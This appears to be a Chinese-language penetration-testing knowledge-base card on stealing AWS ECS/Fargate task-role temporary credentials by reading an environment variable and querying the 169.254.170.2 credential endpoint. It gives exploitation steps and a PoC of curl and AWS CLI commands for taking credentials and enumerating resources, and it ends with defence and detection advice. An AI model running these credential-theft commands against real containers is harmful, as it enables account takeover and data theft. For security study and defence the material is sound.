---
id: cloud-metadata-ecs-fargate-container-credential-env-endpoint
title: ECS/Fargate 容器内窃取任务角色临时凭证：读 AWS_CONTAINER_CREDENTIALS_RELATIVE_URI 请求 169.254.170.2 凭证端点（EC2 IMDS 不可用）
type: scenario
domain: cloud
path: cloud/metadata
technique: ecs-container-credentials-relative-uri-endpoint
tags:
- cloud
- aws
- ecs
- fargate
- metadata
- credential
- container
- imds
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1218
  verified_at: '2026-12-14T05:31:39+08:00'
  notes: 已对照原文全文与图片核对：env 中 ECS_CONTAINER_METADATA_URI 与 AWS_CONTAINER_CREDENTIALS_RELATIVE_URI、169.254.170.2 metadata 返回 family ide-java-task、credentials 返回 RoleArn/AccessKeyId/SecretAccessKey/Token/Expiration 均一致；EC2 IMDS 失败为原文实测；未复跑
url: /docs/cloud/metadata/cloud-metadata-ecs-fargate-container-credential-env-endpoint/
draft: false
kb_aliases:
- ECS 凭证窃取
- AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
- ECS_CONTAINER_METADATA_URI
- 169.254.170.2
- Fargate 元数据凭证
- ECS task role credential
---

## 一句话结论

在 ECS（尤其 Fargate）容器内拿到命令执行后，EC2 IMDS（169.254.169.254）通常不可用；读取环境变量 `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`（及 `ECS_CONTAINER_METADATA_URI`），向 `http://169.254.170.2` 拼接该相对 URI 即可取得任务 IAM 角色的临时凭证（AccessKeyId/SecretAccessKey/Token），用于接管任务角色的 AWS 权限。

## 原理

- **ECS 用独立元数据端点**：ECS 任务的元数据与凭证由 ECS agent 在链路本地地址 `169.254.170.2` 提供，而不是 EC2 IMDS 的 `169.254.169.254`；Fargate 任务不暴露 EC2 IMDS，因此直接请求 `169.254.169.254/latest/api/token` 等会失败（原文实测无响应）。
- **环境变量指路**：容器启动时注入
  - `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI=/v2/credentials/<uuid>` —— 凭证端点的相对路径；
  - `ECS_CONTAINER_METADATA_URI=http://169.254.170.2/v3/<uuid>` —— 任务元数据端点；
  - 另有 `AWS_EXECUTION_ENV=AWS_ECS_FARGATE`、`AWS_DEFAULT_REGION` 等辅助信息。
- **凭证读取**：`curl http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` 返回 JSON，包含 `AccessKeyId`、`SecretAccessKey`、`Token`、`Expiration`、`RoleArn`——即任务角色（task role）的临时凭证；该端点由 agent 以任务身份签发，无需额外认证头。
- **元数据补充**：`curl http://169.254.170.2/v2/metadata` 返回任务/容器元数据（family、task ARN、cluster、container 名等），可用于确认环境、定位同任务其它容器与横向目标。
- **危害边界**：凭证随 task role 策略生效，可直接配置给 AWS CLI/SDK 调用 STS/S3/DynamoDB/Secrets Manager 等；凭证带 `Expiration`，需在有效期内使用，过期后需重新拉取。

## 触发条件

- 已在 ECS 任务容器内获得命令执行（例如经云 IDE 沙箱逃逸，见关联卡）。
- 任务配置了 task role（否则端点无凭证可返回）。
- 容器可访问 `169.254.170.2`（未被网络策略阻断链路本地地址）。
- 目标为 ECS 任务：Fargate 启动类型必须使用该端点；EC2 启动类型通常也注入相同环境变量并由 agent 代理凭证。

## 利用步骤

1. `env | grep -E 'AWS_|ECS_'`，确认 `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` 与 `ECS_CONTAINER_METADATA_URI`。
2. `curl http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` 获取临时凭证 JSON。
3. 写入 `~/.aws/credentials` 或设置 `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN`。
4. `aws sts get-caller-identity` 确认角色，按 `RoleArn` 与策略枚举/操作资源（S3、DynamoDB、Secrets Manager 等）。
5. 可选：`curl http://169.254.170.2/v2/metadata` 获取任务元数据，辅助定位集群/服务与横向路径。

## PoC

```bash
env | grep -E 'AWS_|ECS_'
curl -s http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
curl -s http://169.254.170.2/v2/metadata | jq .
export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
aws sts get-caller-identity
```

原文在 Fargate 容器内实测：`env` 显示 `ECS_CONTAINER_METADATA_URI=http://169.254.170.2/v3/<uuid>` 与 `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI=/v2/credentials/<uuid>`；两次 curl 分别返回任务元数据（family `ide-java-task` 等）与含 `RoleArn`/`AccessKeyId`/`SecretAccessKey`/`Token`/`Expiration` 的凭证 JSON（截图敏感值打码）。

## 变体与关联

- 与 EC2 IMDS 凭证窃取的区别：EC2 走 `169.254.169.254`，IMDSv2 需先 `PUT /latest/api/token` 取 token 再带 `X-aws-ec2-metadata-token`（见 [[cloud-metadata-ssrf-imdsv2-token-credential]]）；ECS 走 `169.254.170.2` + 环境变量相对 URI，无需 token 头。
- 入口承接：同一原文的云 IDE 沙箱逃逸 [[cloud-ide-theia-command-palette-task-run-selected-text-terminal-escape]]。
- 容器内其它凭据面：`~/.aws/credentials`、注入的 secret 环境变量、K8s ServiceAccount token 等，可按需组合。
- 边界：任务未配 task role、网络策略阻断 `169.254.170.2`、或环境变量被清理时失效；凭证过期需重新拉取。

## 检测与防御

- 防御：task role 最小权限；不要把长期 AK 注入容器；在 SDK 不依赖时用网络策略阻断容器访问 `169.254.170.2`；用 CloudTrail 监控任务角色临时凭证的异常调用；IDE/业务容器不挂载敏感证书与密钥。
- 检测：容器内进程访问 `169.254.170.2` 的 `/v2/credentials/`、`/v2/metadata`；`env` 出现 `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` 后紧接 AWS API 调用；CloudTrail 中任务角色凭证在非预期源 IP/地域的调用。
